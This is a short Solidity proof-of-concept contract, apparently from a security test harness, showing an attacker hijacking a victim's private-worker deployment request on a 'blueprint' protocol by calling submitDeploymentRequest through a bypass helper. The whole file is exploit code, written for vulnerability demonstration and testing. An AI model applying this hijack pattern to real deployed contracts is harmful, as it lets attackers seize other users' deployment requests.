// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address privateWorker = address(0xCAFE);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("private-deployment-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, url
        );

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")),
            pid,
            reqID
        );

        vm.prank(attacker);
        bool ok = _bypass("privateWorkerRequestHijack", address(blueprint), data);
        assertTrue(ok, "attacker could not hijack private-worker deployment request");
    }
}
